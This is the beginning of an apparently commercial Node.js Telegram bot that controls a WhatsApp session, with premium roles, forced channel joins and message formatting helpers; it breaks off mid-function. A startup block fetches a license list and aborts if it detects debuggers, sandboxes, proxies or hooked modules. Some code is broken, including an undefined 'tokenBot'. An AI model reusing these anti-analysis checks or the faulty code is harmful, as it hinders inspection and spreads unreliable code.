const { Telegraf, RichMessage, Markup, session } = require("@icanseeuanywhere/telekaf"); 
const fs = require("fs");
const path = require("path");
const moment = require("moment-timezone");
const {
  makeWASocket,
  makeInMemoryStore,
  fetchLatestBaileysVersion,
  useMultiFileAuthState,
  DisconnectReason,
  generateWAMessageFromContent,
  generateWAMessage,
} = require("@whiskeysockets/baileys");
const pino = require("pino");
const chalk = require("chalk");
const readline = require('readline');
const axios = require('axios');
const { BOT_TOKEN, OWNER_IDS, EMOJI } = require('./config.js');
const crypto = require("crypto");
const sessionPath = './session';
let bots = [];
const bot = new Telegraf(BOT_TOKEN);
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));
// === Path File ===
const premiumFile = "./database/premiums.json";
const adminFile = "./database/admins.json";
// === Path File Tambahan untuk Fitur Baru ===
const channelsFile = "./database/channels.json";
const groupPremiumsFile = "./database/group_premiums.json";

// Inisialisasi file database tambahan jika belum ada
if (!fs.existsSync(channelsFile)) fs.writeFileSync(channelsFile, JSON.stringify([], null, 2));
if (!fs.existsSync(groupPremiumsFile)) fs.writeFileSync(groupPremiumsFile, JSON.stringify([], null, 2));

// === Rich HTML Builder & Photos ===
const { RichHTMLBuilder: HTML } = RichMessage;
const PHOTOS = [
  "https://files.catbox.moe/j6yea0.png",
  "https://files.catbox.moe/j6yea0.png",
  "https://files.catbox.moe/j6yea0.png"
];

// === Premium Custom Emoji (ID dari pengguna) ===
const PREMIUM_EMOJI_IDS = {
  bolt: "6253483549890973859", dev: "5244477062114206748",
  tag: "5298877105000439431", clock: "5258258882022612173",
  phone: "5850292279503228917", chart: "6154657967317717391",
  dot: "5472155735196448079", music: "5258289810082111221",
  gear: "5258096772776991776", fire: "5334725814040674667",
  tools: "5462921117423384478", heart: "5348373562249980047",
  brain: "5271912827869737544", hourglass: "5787432469598835099",
  skull: "5285535716808342592", success: "5980930633298350051",
  warning: "6271786398404055377", error: "5462998469784393745",
  info: "5452026937172048380", search: "5429571366384842791",
  download: "6096080291347042802", upload: "5258134813302332906",
  shield: "5197288647275071607", crown: "5433758796289685818",
  star: "5438496463044752972", rocket: "5188481279963715781",
  gift: "5203996991054432397", wave: "5334607672375254726",
  sparkle: "5348181392528253881", flower: "5215637237189855596",
  lock: "5258476306152038031", key: "5278573677900752088",
  megaphone: "5260268501515377807", book: "5258328383183396223",
  smile: "5267260261596669842", money: "5258204546391351475",
  medal: "5440539497383087970", thinking: "5278747228939236605",
  paint: "5350354474181343974", game: "5258508428212445001",
  bulb: "5355014749920709843", question: "5348337458754894202",
  robot: "5296447931627352804", trophy: "5368617177635107810",
  note: "5197269100878907942", backup: "5213002459437342368",
  restore: "5404843113652970870", broadcast: "5213391561999526028",
  user: "5258011929993026890", group: "5258513401784573443",
  calendar: "5413879192267805083", quote: "5190599274366251690",
  dare: "5463154755054349837", stop: "5398038979217989221",
  trash: "5445267414562389170", repeat: "5260687119092817530",
  clean: "5235929467309796721", id: "5301096984617166561",
  unlock: "5429405838345265327", pencil: "5364265065799239497",
  check: "5206607081334906820", cross: "5337249876126215335",
  lightning: "6116230388114265347", heartbeat: "5449856492628901980",
  blackhole: "5285361500049910055", void: "5285272864809832835",
  sparkles: "5325547803936572038"
};

// Menghasilkan custom emoji Telegram; fallback tetap berupa emoji biasa.
function e(name, fallback = "✨") {
  const id = PREMIUM_EMOJI_IDS[name];
  return id ? `<tg-emoji emoji-id="${id}">${fallback}</tg-emoji>` : fallback;
}

// Helper tombol Rich Message yang dipakai oleh menu-menu di bawah.
function richButtonGrid(rows) {
  return rows.map(row => row.join('')).join('\n');
}

function richButton(text, callbackData, style = "default") {
  const safeData = String(callbackData)
    .replace(/&/g, "&amp;")
    .replace(/"/g, "&quot;");

  return `<tg-button type="callback_data" style="${style}" data="${safeData}" size="extra-large">${text}</tg-button>`;
}

function richUrlButton(text, url, style = "default") {
  return `<tg-button type="url" style="${style}" url="${url}">${text}</tg-button>`;
}


function escapeHTML(str = '') {
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

// === Fungsi Load & Save JSON ===
const loadJSON = (filePath) => {
  try {
    const data = fs.readFileSync(filePath);
    return JSON.parse(data);
  } catch (err) {
    console.error(chalk.red(`Gagal memuat file ${filePath}:`), err);
    return [];
  }
};

const saveJSON = (filePath, data) => {
  fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
};

// === Load Semua Data Saat Startup ===
let adminUsers = loadJSON(adminFile);
let premiumUsers = loadJSON(premiumFile);
let requiredChannels = loadJSON(channelsFile);
let groupPremiums = loadJSON(groupPremiumsFile);

// === Middleware Role ===
const checkOwner = (ctx, next) => {
  const userId = ctx.from.id.toString(); 
  if (!OWNER_IDS.includes(userId)) {
    return ctx.reply("❗Mohon Maaf Fitur Ini Khusus Owner");
  }

  return next();
};

const checkAdmin = (ctx, next) => {
  if (!adminUsers.includes(ctx.from.id.toString())) {
    return ctx.reply("❗ Mohon Maaf Fitur Ini Khusus Admin.");
  }
  next();
};

const checkPremium = (ctx, next) => {
  const userId = ctx.from.id.toString();
  const chatId = ctx.chat.id.toString();
  
  const isGroupPrem = groupPremiums.includes(chatId);
  const isUserPrem = premiumUsers.includes(userId);

  if (!isGroupPrem && !isUserPrem) {
    return ctx.reply("❗ Mohon Maaf Fitur Ini Khusus Premium.");
  }
  next();
};

// === Middleware Force Join Channel dengan Rich Message ===
const checkForceJoin = async (ctx, next) => {
  if (!requiredChannels || requiredChannels.length === 0) return next();
  if (ctx.from && OWNER_IDS.includes(ctx.from.id.toString())) return next();

  const userId = ctx.from.id;
  let notJoinedChannels = [];

  for (const ch of requiredChannels) {
    try {
      const chatMember = await ctx.telegram.getChatMember(ch, userId);
      if (!['creator', 'administrator', 'member'].includes(chatMember.status)) {
        notJoinedChannels.push(ch);
      }
    } catch (e) {
      notJoinedChannels.push(ch);
    }
  }

  if (notJoinedChannels.length > 0) {
    let joinBuilder = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, `${e("bolt", "✨")} AKSES DITOLAK`)
      .divider()
      .paragraph(`${e("dev", "✨")} Kamu belum join channel silahkan Join dulu channel di bawah!`)
      .paragraph("Setelah join, klik tombol cek atau ketik /start lagi.");

    // Membuat button row secara dinamis berdasarkan channel yang belum di-join di /setch
    for (const ch of notJoinedChannels) {
      let cleanCh = ch.replace('@', '');
      joinBuilder.buttonRow(
        [
          { text: `${e("tag", "✨")} Click To Join Channel And Get Access To Bot ${ch}`, url: `https://t.me/${cleanCh}`, style: 'success' }
        ],
        'center'
      );
    }

    // Tombol untuk refresh/cek status setelah join
    joinBuilder.buttonRow(
      [
        { text: '${e("clock", "✨")} Click Here To Check If You Done Join All Channel', callbackData: "check_join_status", style: 'primary' }
      ],
      'center'
    );

    joinBuilder.footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0");

    const deniedMsg = joinBuilder.build();
    return ctx.sendRichMessage(deniedMsg, {
      parse_mode: "HTML",
    });
  }

  return next();
};

// === Fungsi Admin / Premium ===
const addadmin = (userId) => {
  if (!adminUsers.includes(userId)) {
    adminUsers.push(userId);
    saveJSON(adminFile, adminUsers);
  }
};

const removeAdmin = (userId) => {
  adminUsers = adminUsers.filter((id) => id !== userId);
  saveJSON(adminFile, adminUsers);
};

const addpremium = (userId) => {
  if (!premiumUsers.includes(userId)) {
    premiumUsers.push(userId);
    saveJSON(premiumFile, premiumUsers);
  }
};

const removePremium = (userId) => {
  premiumUsers = premiumUsers.filter((id) => id !== userId);
  saveJSON(premiumFile, premiumUsers);
};
bot.use(session());

let sock = null;
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = "";
const usePairingCode = true;
///////// RANDOM IMAGE JIR \\\\\\\
const randomImages = [
"https://files.catbox.moe/j6yea0.png",
];

const getRandomImage = () =>
  randomImages[Math.floor(Math.random() * randomImages.length)];

// Fungsi untuk mendapatkan waktu uptime
const getUptime = () => {
  const uptimeSeconds = process.uptime();
  const hours = Math.floor(uptimeSeconds / 3600);
  const minutes = Math.floor((uptimeSeconds % 3600) / 60);
  const seconds = Math.floor(uptimeSeconds % 60);

  return `${hours}h ${minutes}m ${seconds}s`;
};

const question = (query) =>
  new Promise((resolve) => {
    const rl = require("readline").createInterface({
      input: process.stdin,
      output: process.stdout,
    });
    rl.question(query, (answer) => {
      rl.close();
      resolve(answer);
    });
  });

const GITHUB_TOKEN_LIST_URL =
  "https://raw.githubusercontent.com/ripperpinntmvn-code/t20/refs/heads/main/token.json";

async function fetchValidTokens() {
  try {
    const response = await axios.get(GITHUB_TOKEN_LIST_URL);
    return response.data.tokens;
  } catch (error) {
    console.error(chalk.red("❌ Gagal mengambil daftar token dari GitHub:", error.message));
    return [];
  }
}
async function validateToken() {
  console.log(chalk.blue("🔍 Memeriksa apakah token bot valid..."));

console.log(chalk.bold.blue("Sedang Mengecek Database..."));

//BYPASS
const axios = require('axios');

try {
  if (
    typeof axios.get !== 'function' ||
    typeof axios.create !== 'function' ||
    typeof axios.interceptors !== 'object' ||
    !axios.defaults
  ) {
    console.error(`[SECURITY] Axios telah dimodifikasi`);
    process.abort();
  }

  if (
    axios.interceptors.request.handlers.length > 0 ||
    axios.interceptors.response.handlers.length > 0
  ) {
    console.error(`[SECURITY] Axios interceptor aktif (suki terdeteksi)`);
    process.abort();
  }

  const env = process.env;
  if (
    env.HTTP_PROXY || env.HTTPS_PROXY || env.NODE_TLS_REJECT_UNAUTHORIZED === '0'
  ) {
    console.error(`[SECURITY] Proxy atau TLS bypass aktif`);
    process.abort();
  }

  const execArgs = process.execArgv.join(' ');
  if (/--inspect|--debug|repl|vm2|sandbox/i.test(execArgs)) {
    console.error(`[SECURITY] Debugger / sandbox / VM terdeteksi`);
    process.abort();
  }

  const realToString = Function.prototype.toString.toString();
  if (Function.prototype.toString.toString() !== realToString) {
    console.error(`[SECURITY] Function.toString dibajak`);
    process.abort();
  }

  const mod = require('module');
  const _load = mod._load.toString();
  if (!_load.includes('tryModuleLoad') && !_load.includes('Module._load')) {
    console.error(`[SECURITY] Module._load telah dibajak`);
    process.abort();
  }

  const cache = Object.keys(require.cache || {});
  const suspicious = cache.filter(k =>
    k.includes('axios') &&
    !/node_modules[\\/]+axios[\\/]+(dist[\\/]+node[\\/]+axios\.cjs|index\.js)$/.test(k)
  );

  if (suspicious.length > 0) {
    console.error(`[SECURITY] require.cache mencurigakan`);
    process.abort();
  }

} catch (err) {
  console.error(`[SECURITY] Proteksi gagal jalan:`, err);
  process.abort();
}
console.log("✅ BYPASS MU AMPAZ DEK 🤓 ./Calonmantuibulu");

  const validTokens = await fetchValidTokens();
  const botId = BOT_TOKEN.split(':')[0];
  if (!validTokens.includes(botId)) {
    console.log(chalk.red("═══════════════════════════════════════════"));
    console.log(chalk.bold.red("ID TOKEN ANDA TIDAK TERDAFTAR DI DATA BASE !!!"));
    console.log(chalk.red("═══════════════════════════════════════════"));
    process.exit(1);
  }

  console.log(chalk.green(`[!] System: ID Token Kamu Terdaftar Dalam Database! Terimakasih Sudah Membeli Script Ini.\n`));
  startBot();
}

function startBot() {
  console.clear();
  console.log(chalk.bold.red(`
··························································
·  ▄▀█ █▀█ █▀▀ █░█ █▀▀ █▀█ █▄█   █▀▄▀█ ▄▀█ █▀▀ █ █▀▀
·  █▀█ █▀▄ █▀▀ █▀█ █▀▀ █▄█ ░█░   █░▀░█ █▀█ █▄█ █ █▀▀
·  █░█ █░█ █▄▄ █░█ █▄▄ █░█ ░█░   █░░░█ █░█ █░█ █ █▄▄
··························································
  `));
  console.log(
    chalk.bold.green(`
⡡═―—⊱ ⎧ AC NIH DEK ⎭ ⊰―—═⡡
ᯓ★ Script Name : Archery Magic
ᯓ★ Version : 3.0 Gen 1 Rich mode
ᯓ★ Developer : @Calonmantuibulu
ᯓ★ About Dev : @TwentyCh
ᯓ★ Informasi Apol : @InformationArchery
⡡═―—⊱ ⎧ Bot Connected ⎭ ⊰―—═⡡
`));
}

validateToken();

// WhatsApp Connection
const store = makeInMemoryStore({ logger: pino().child({ level: 'silent', stream: 'store' }) });

const startSesi = async () => {
  const { state, saveCreds } = await useMultiFileAuthState('./session');
  const { version } = await fetchLatestBaileysVersion();

  const connectionOptions = {
    version,
    keepAliveIntervalMs: 30000,
    printQRInTerminal: false,
    logger: pino({ level: "silent" }),
    auth: state,
    browser: ['Mac OS', 'Safari', '10.15.7'],
    getMessage: async (key) => ({
      conversation: 'P',
    }),
  };

  sock = makeWASocket(connectionOptions);
  sock.ev.on('creds.update', saveCreds);
  store.bind(sock.ev);

  sock.ev.on('connection.update', (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === 'open') {
      sock.newsletterFollow("");
      isWhatsAppConnected = true;
      console.log(chalk.red.bold(`
╭─────────────────────────────╮
│ ${chalk.white('Berhasil Tersambung')}
╰─────────────────────────────╯`));
    }

    if (connection === 'close') {
      const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;

      if (shouldReconnect) {
        startSesi();
      }

      isWhatsAppConnected = false;
    }
  });
};

const checkWhatsAppConnection = (ctx, next) => {
if (!isWhatsAppConnected) {
  const connMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "❌ WHATSAPP TERPUTUS")
    .divider()
    .paragraph("WhatsApp Belum terhubung")
    .buttonRow([{ text: 'Developer Of This Bot', url: 'https://t.me/Calonmantuibulu', style: 'primary' }], 'center')
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();
  return ctx.sendRichMessage(connMsg, { parse_mode: "HTML" });
}
next();
};

// === FITUR TAMBAHAN (Dengan Tabel Rich Message) ===

// 1. /setch @usn1 @usn2 ...
bot.command("setch", checkOwner, async (ctx) => {
  const args = ctx.message.text.split(" ").slice(1);
  if (args.length === 0) {
    const errSet = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, "❌ FORMAT SALAH")
      .divider()
      .paragraph("Contoh penggunaan:\n<code>/setch @ch1 @ch2</code>")
      .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
      .build();
    return ctx.sendRichMessage(errSet, { parse_mode: "HTML" });
  }

  requiredChannels = args;
  saveJSON(channelsFile, requiredChannels);

  let tableData = [["INFORMATION", "DETAIL"]];
  for (const ch of requiredChannels) {
    tableData.push([escapeHTML(ch), "Berhasil Tersimpan"]);
  }

  let successSet = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "✅ SET CHANNEL BERHASIL")
    .divider()
    .table(tableData, { bordered: true, striped: true, hasHeader: true })
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();

  return ctx.sendRichMessage(successSet, { parse_mode: "HTML" });
});

// 2. /listch untuk melihat seluruh channel beserta status admin bot dalam bentuk tabel
bot.command("listch", checkOwner, async (ctx) => {
  if (!requiredChannels || requiredChannels.length === 0) {
    let emptyCh = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, "📋 LIST CHANNEL")
      .divider()
      .paragraph("Belum ada channel yang di-set. Gunakan <code>/setch</code> terlebih dahulu.")
      .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
      .build();
    return ctx.sendRichMessage(emptyCh, { parse_mode: "HTML" });
  }

  let tableData = [["INFORMATION", "DETAIL"]];
  for (const ch of requiredChannels) {
    let statusText = "Bot Belum Admin ❌";
    try {
      const botMember = await ctx.telegram.getChatMember(ch, ctx.botInfo.id);
      if (['creator', 'administrator'].includes(botMember.status)) {
        statusText = "Bot Sudah Admin ✅";
      }
    } catch (e) {
      statusText = "Bot Belum Admin ❌";
    }
    tableData.push([escapeHTML(ch), statusText]);
  }

  let listChMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "📋 DAFTAR CHANNEL FORCE JOIN")
    .divider()
    .table(tableData, { bordered: true, striped: true, hasHeader: true })
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();

  return ctx.sendRichMessage(listChMsg, { parse_mode: "HTML" });
});

// 3. /delch untuk menghapus semua channel yang telah di-set
bot.command("delch", checkOwner, async (ctx) => {
  requiredChannels = [];
  saveJSON(channelsFile, requiredChannels);

  let delChMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🗑️ HAPUS CHANNEL")
    .divider()
    .paragraph("Semua daftar channel Force Join berhasil dihapus.")
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();

  return ctx.sendRichMessage(delChMsg, { parse_mode: "HTML" });
});

// 4. /addgroup untuk memberikan akses Premium ke seluruh member di grup tersebut
bot.command("addgroup", checkOwner, async (ctx) => {
  if (ctx.chat.type === 'private') {
    let errGroup = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, "❌ GAGAL")
      .divider()
      .paragraph("Perintah ini hanya bisa digunakan di dalam grup!")
      .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
      .build();
    return ctx.sendRichMessage(errGroup, { parse_mode: "HTML" });
  }

  const chatId = ctx.chat.id.toString();
  if (groupPremiums.includes(chatId)) {
    let alreadyGroup = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, "ℹ️ INFORMASI GRUP")
      .divider()
      .paragraph("Grup ini sudah terdaftar sebagai Grup Premium.")
      .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
      .build();
    return ctx.sendRichMessage(alreadyGroup, { parse_mode: "HTML" });
  }

  groupPremiums.push(chatId);
  saveJSON(groupPremiumsFile, groupPremiums);

  let successGroup = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🌟 GRUP PREMIUM AKTIF")
    .divider()
    .paragraph("Berhasil! Seluruh member di grup ini sekarang mendapatkan akses Premium.")
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();

  return ctx.sendRichMessage(successGroup, { parse_mode: "HTML" });
});

// 5. /delgroup untuk menghapus akses Premium pada grup tersebut
bot.command("delgroup", checkOwner, async (ctx) => {
  if (ctx.chat.type === 'private') {
    let errGroup = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, "❌ GAGAL")
      .divider()
      .paragraph("Perintah ini hanya bisa digunakan di dalam grup!")
      .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
      .build();
    return ctx.sendRichMessage(errGroup, { parse_mode: "HTML" });
  }

  const chatId = ctx.chat.id.toString();
  if (!groupPremiums.includes(chatId)) {
    let notGroup = new HTML()
      .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
      .heading(1, "ℹ️ INFORMASI GRUP")
      .divider()
      .paragraph("Grup ini tidak terdaftar dalam daftar Grup Premium.")
      .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
      .build();
    return ctx.sendRichMessage(notGroup, { parse_mode: "HTML" });
  }

  groupPremiums = groupPremiums.filter(id => id !== chatId);
  saveJSON(groupPremiumsFile, groupPremiums);

  let delGroupMsg = new HTML()
    .slideshow(`<img src="${PHOTOS[0]}"/>`, `<img src="${PHOTOS[1]}"/>`)
    .heading(1, "🚫 GRUP PREMIUM DICABUT")
    .divider()
    .paragraph("Akses Premium untuk grup ini telah dihapus.")
    .footer("ꜱᴄʀɪᴘᴛ ᴀʀᴄʜᴇʀʏ ᴍᴀɢɪᴄ ᴠ3.0")
    .build();

  return ctx.sendRichMessage(delGroupMsg, { parse_mode: "HTML" });
});

// Handler callback untuk tombol cek status join
bot.action("check_join_status", async (ctx) => {
  const userId = ctx.from.id;
  let notJoinedChannels = [];

  for (const ch of requiredChannels) {
    try {
      const chatMember = await ctx.telegram.getChatMember(ch, userId);
      if (!['creator', 'administrator', 'member'].includes(chatMember.status)) {
        notJoinedChannels.push(ch);
      }
    } catch (e) {
      notJoinedChannels.push(ch);
    }
  }

  if (notJoinedChannels.length > 0) {
    return ctx.answerCbQuery("❌ Kamu belum bergabung ke semua channel yang diwajibkan!", { show_alert: true });
  }

  await ctx.answerCbQuery("✅ Terima kasih sudah bergabung! Silakan gunakan bot kembali.");
  try {
    await ctx.deleteMessage();
  } catch (e) {}
});

function stripTgEmoji(html) {
  if (!html) return '';

  return String(html)
    .replace(
      /<tg-emoji\b[^>]*>([\s\S]*?)<\/tg-emoji>/gi,
      '$1'
    )
    .replace(/<img\b[^>]*\/?>/gi, '')
    .replace(/&nbsp;|&#160;|&#xA0;/gi, ' ')
    .trim();
}


// ============================================
// PREMIUM EMOJI + TELEGRAM HTML CONVERTER
// ============================================

// Hapus custom emoji hanya untuk fallback
function stripTgEmoji(html) {
  return String(html || '')
    .replace(
      /<tg-emoji\b[^>]*>([\s\S]*?)<\/tg-emoji>/gi,
      '$1'
    );
}

// Pertahankan Premium Emoji untuk pengiriman utama
function toTelegramHTML(html) {
  if (!html) return '';

  let out = String(html)
    .replace(/\r\n?/g, '\n')
    .replace(/&nbsp;|&#160;|&#xA0;/gi, ' ');

  // Hapus media yang tidak didukung pada pesan teks
  out = out.replace(/<img\b[^>]*\/?>/gi, '');

  // Konversi tabel menjadi informasi yang rapi
  out = out.replace(
    /<tr\b[^>]*>([\s\S]*?)<\/tr>/gi,
    (_, row) => {
      const cells = [...row.matchAll(
        /<t[dh]\b[^>]*>([\s\S]*?)<\/t[dh]>/gi
      )].map(x => x[1].trim());

      if (!cells.length) return '';

      return '\n• ' + cells.join(' : ') + '\n';
    }
  );

  out = out
    .replace(/<\/?table\b[^>]*>/gi, '\n')
    .replace(/<\/?(?:thead|tbody|tfoot)\b[^>]*>/gi, '');

  // Pertahankan blockquote Telegram
  out = out
    .replace(/<blockquote\b[^>]*>/gi, '<blockquote>')
    .replace(/<\/blockquote>/gi, '</blockquote>\n');

  // Details dan summary
  out = out
    .replace(/<\/?details\b[^>]*>/gi, '')
    .replace(/<summary\b[^>]*>/gi, '<b>')
    .replace(/<\/summary>/gi, '</b>\n');

  // Baris dan paragraf
  out = out
    .replace(/<br\s*\/?>/gi, '\n')
    .replace(/<\/(?:p|div|section|article|h[1-6])>/gi, '\n')
    .replace(/<(?:p|div|section|article|h[1-6])\b[^>]*>/gi, '');

    // Pertahankan link
  out = out
    .replace(/<a\b[^>]*?\bhref=(["'])(.*?)\1[^>]*>/gi, '<a href="$2">')
    .replace(/<a\b(?![^>]*\bhref=)[^>]*>/gi, '');

  const allowed =
    'b|strong|i|em|u|ins|s|strike|del|code|pre|blockquote|tg-emoji|a';

  out = out.replace(
    new RegExp(`<(?!/?(?:${allowed})\\b)[^>]*>`, 'gi'),
    ''
  );

  // Bersihkan entity ampersand yang tidak valid
  out = out.replace(
    /&(?!amp;|lt;|gt;|quot;|#\d+;|#x[0-9a-f]+;)/gi,
    '&amp;'
  );

  return out
    .replace(/[ \t]+\n/g, '\n')
    .replace(/\n{2,}(<blockquote>)/g, '\n$1')
    .replace(/(<\/blockquote>)\n{2,}/g, '$1\n')
    .replace(/\n{3,}/g, '\n\n')
    .trim();
}

// Fallback jika custom emoji tidak didukung
function removePremiumEmoji(html) {
  return String(html || '')
    .replace(
      /<tg-emoji\b[^>]*>([\s\S]*?)<\/tg-emoji>/gi,
      '$1'
    );
}


// Konversi HTML menjadi teks biasa
function richToPlain(html) {
  return String(html || '')
    .replace(/<br\s*\/?>/gi, '\n')
    .replace(/<\/blockquote>/gi, '\n')
    .replace(/<blockquote\b[^>]*>/gi, '')
    .replace(/<[^>]*>/g, '')
    .replace(/&nbsp;|&#160;|&#xA0;/gi, ' ')
    .replace(/&amp;/gi, '&')
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"')
    .replace(/&#39;/gi, "'")
    .replace(/\n{3,}/g, '\n\n')
    .trim();
}

function telegramPlainText(html) {
  return stripTgEmoji(html)
    .replace(/<br\s*\/?>/gi, '\n')
    .replace(/<\/(?:p|div|tr|blockquote|section)>/gi, '\n')
    .replace(/<t[dh]\b[^>]*>/gi, '• ')
    .replace(/<\/t[dh]>/gi, ' : ')
    .replace(/<[^>]*>/g, '')
    .replace(/&nbsp;/gi, ' ')
    .replace(/&amp;/gi, '&')
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/\n{3,}/g, '\n\n')
    .trim();
}


const errInfo = (err) =>
  err.response?.data?.description ||
  (err.response?.data ? JSON.stringify(err.response.data) : null) ||
  err.message;

// Rich API: newline tidak jadi baris baru, jadi ubah ke <br>
function toRichHTML(html) {
  return String(html || '')
    .replace(/\r\n?/g, '\n')
    // newline di sekitar tag blok dibuang supaya tidak ada jarak ganda
    .replace(/\n*(<\/?(?:blockquote|table|tr|td|th)\b[^>]*>)\n*/gi, '$1')
    .replace(/\n/g, '<br>');
}

// Potong HTML tanpa merusak tag (caption max 1024, pesan max 4096)
function safeCut(html, max) {
  if (html.length <= max) return html;
  let cut = html.slice(0, max);
  const nl = cut.lastIndexOf('\n');
  if (nl > max * 0.5) cut = cut.slice(0, nl);
  cut = cut.replace(/<[^>]*$/, '');

  const open = [];
  for (const m of cut.matchAll(/<(\/?)([a-z-]+)\b[^>]*>/gi)) {
    const tag = m[2].toLowerCase();
    if (m[1]) {
      const i = open.lastIndexOf(tag);
      if (i !== -1) open.splice(i, 1);
    } else open.push(tag);
  }
  return cut + open.reverse().map(t => `</${t}>`).join('');
}

// ===== CEK EMOJI PREMIUM =====
const emojiCache = new Map(); // id -> emoji asli | null (tidak valid)
const normEmoji = (s) => String(s || '').replace(/[\uFE0E\uFE0F]/g, '').trim();

async function loadEmojiInfo(ids) {
  const need = [...new Set(ids)].filter(id => !emojiCache.has(id));
  if (!need.length) return;
  try {
    const res = await axios.post(
      `https://api.telegram.org/bot${tokenBot}/getCustomEmojiStickers`,
      { custom_emoji_ids: need.slice(0, 200) },
      { timeout: 10000 }
    );
    const found = new Map((res.data?.result || []).map(s => [s.custom_emoji_id, s.emoji]));
    for (const id of need) emojiCache.set(id, found.get(id) ?? null);
  } catch (err) {
    console.log('[EMOJI CHECK]', errInfo(err));
  }
}

async function checkEmojiMap(map) {
  const names = Object.keys(map);
  for (let i = 0; i < names.length; i += 200) {
    await loadEmojiInfo(names.slice(i, i + 200).map(n => map[n]));
  }
  const bad = names.filter(n => emojiCache.get(map[n]) === null);
  console.log(
    bad.length
      ? `[EMOJI MAP] ID tidak valid: ${bad.join(', ')}`
      : `[EMOJI MAP] ${names.length} emoji valid`
  );
}

// ===== KIRIM =====
async function postRich(chatId, richHtml, photoUrl, replyMarkup) {
  try {
    const payload = {
      chat_id: chatId,
      rich_message: {
        html: photoUrl ? `<img src="${photoUrl}">${richHtml}` : richHtml
      }
    };
    if (replyMarkup) payload.reply_markup = replyMarkup;

    const res = await axios.post(
      `https://api.telegram.org/bot${tokenBot}/sendRichMessage`,
      payload,
      { timeout: 15000 }
    );
    if (res.data?.ok) return res.data.result.message_id;
    console.log('[RICH API] not ok:', JSON.stringify(res.data));
  } catch (err) {
    console.log('[RICH API]', errInfo(err));
  }
  return null;
}

// Perbaiki semua <tg-emoji>: ID tidak valid dibuang, glyph disamakan dengan aslinya
async function cleanEmoji(html) {
  const re = /<tg-emoji\b[^>]*?emoji-id=["']?(\d+)["']?[^>]*>([\s\S]*?)<\/tg-emoji>/gi;
  const ids = [...String(html).matchAll(re)].map(m => m[1]);
  if (!ids.length) return html;

  await loadEmojiInfo(ids);

  const bad = new Set();
  const out = String(html).replace(re, (m, id, inner) => {
    if (!emojiCache.has(id)) {
      return /\p{Extended_Pictographic}/u.test(inner) ? m : inner;   // belum bisa dicek
    }
    const real = emojiCache.get(id);
    if (real === null) { bad.add(id); return inner; }                // ID tidak valid
    return `<tg-emoji emoji-id="${id}">${real}</tg-emoji>`;          // glyph asli
  });

  if (bad.size) console.log('[EMOJI ID INVALID]', [...bad]);
  return out;
}

const noLinks = (h) => String(h).replace(/<\/?a\b[^>]*>/gi, '');

// Ubah tombol Rich HTML menjadi inline_keyboard Telegram untuk fallback standar.
function richMarkupToTelegramKeyboard(markup) {
  if (!markup) return undefined;
  if (typeof markup !== "string") return markup;

  const rows = [];
  const rowParts = markup.split(/\r?\n/).filter(Boolean);

  for (const rowPart of rowParts) {
    const buttons = [];
    const re = /<tg-button\b([^>]*)>([\s\S]*?)<\/tg-button>/gi;
    let match;

    while ((match = re.exec(rowPart))) {
      const attrs = match[1];
      const label = richToPlain(match[2]).trim();
